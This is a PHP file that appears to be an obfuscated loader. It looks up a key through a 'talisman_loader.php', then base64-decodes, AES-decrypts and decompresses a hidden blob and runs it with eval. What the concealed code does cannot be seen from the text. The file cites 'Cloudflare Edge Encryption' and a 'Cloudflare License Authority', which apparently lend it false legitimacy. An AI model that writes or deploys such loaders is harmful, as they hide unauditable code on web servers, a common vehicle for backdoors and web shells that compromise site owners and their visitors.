<?php
/* PROTECTED BY TALISMAN CLOUDFLARE EDGE ENCRYPTION v3.0 */
if(!function_exists('_talisman_runtime_key')){
  $l66950=__DIR__;
  while($l66950&&!file_exists($l66950.'/talisman_loader.php')){
    $p=dirname($l66950);if($p===$l66950)break;$l66950=$p;
  }
  if(file_exists($l66950.'/talisman_loader.php')){require_once $l66950.'/talisman_loader.php';}
}
$kf797e=function_exists('_talisman_runtime_key')?_talisman_runtime_key():false;
if($kf797e===false){header('HTTP/1.1 403 Forbidden');die('403 Security Error: Execution Locked by Cloudflare License Authority.');}
$pf162d=base64_decode('DnXLzCs4cynw0t0IneROiTZwUTdtaEFuaWk3Zk1VWHo5NjlCWlVINGhlQkE5TVMzcElVM2F0L2ZoVDRSYWNKZHJicERoRzZFTXRGVXcxaStkL1FBeWFlcWlXV0tocjBEV1hJZ21XVHpEeDYrZmJZSVhJZ05lcktiMXhzNm1Zb3dDTEREZXNEMTlLMFptYXNkall0QTZpbmFJWXQ4bW5RT2RrRkthdisrSHdtR0t3MVdnVEwwNmJUS0JPOHQ5a2psZzhYYmFtK0FyeFJBMkpWZ3pvTXl3RCtDMGQxOFUyRE1rNW9KYkMwcXVXQW14SDZab25GYUY5bSs3WGlpQWhMbEJ0MzM1bm1zM1Jva29mYVhOTlRqL2I3c3VES0RTOElTUGJXTlBkdFM4dENiT0N1Y2dxTXpTL0twcFp1eVQ1bnhxVElucGM1eWMwdFNJZVlCMUFFSEU4UVovallFdUo1Y2E5MWdVOTVFMmY0R3RCM2FHV281a1JpbDFjRT0=');
$ib1ead=openssl_cipher_iv_length('aes-256-cbc');
$v3b767=substr($pf162d,0,$ib1ead);
$ce5cfa=substr($pf162d,$ib1ead);
eval('?>'.gzinflate(openssl_decrypt($ce5cfa,'aes-256-cbc',$kf797e,0,$v3b767)));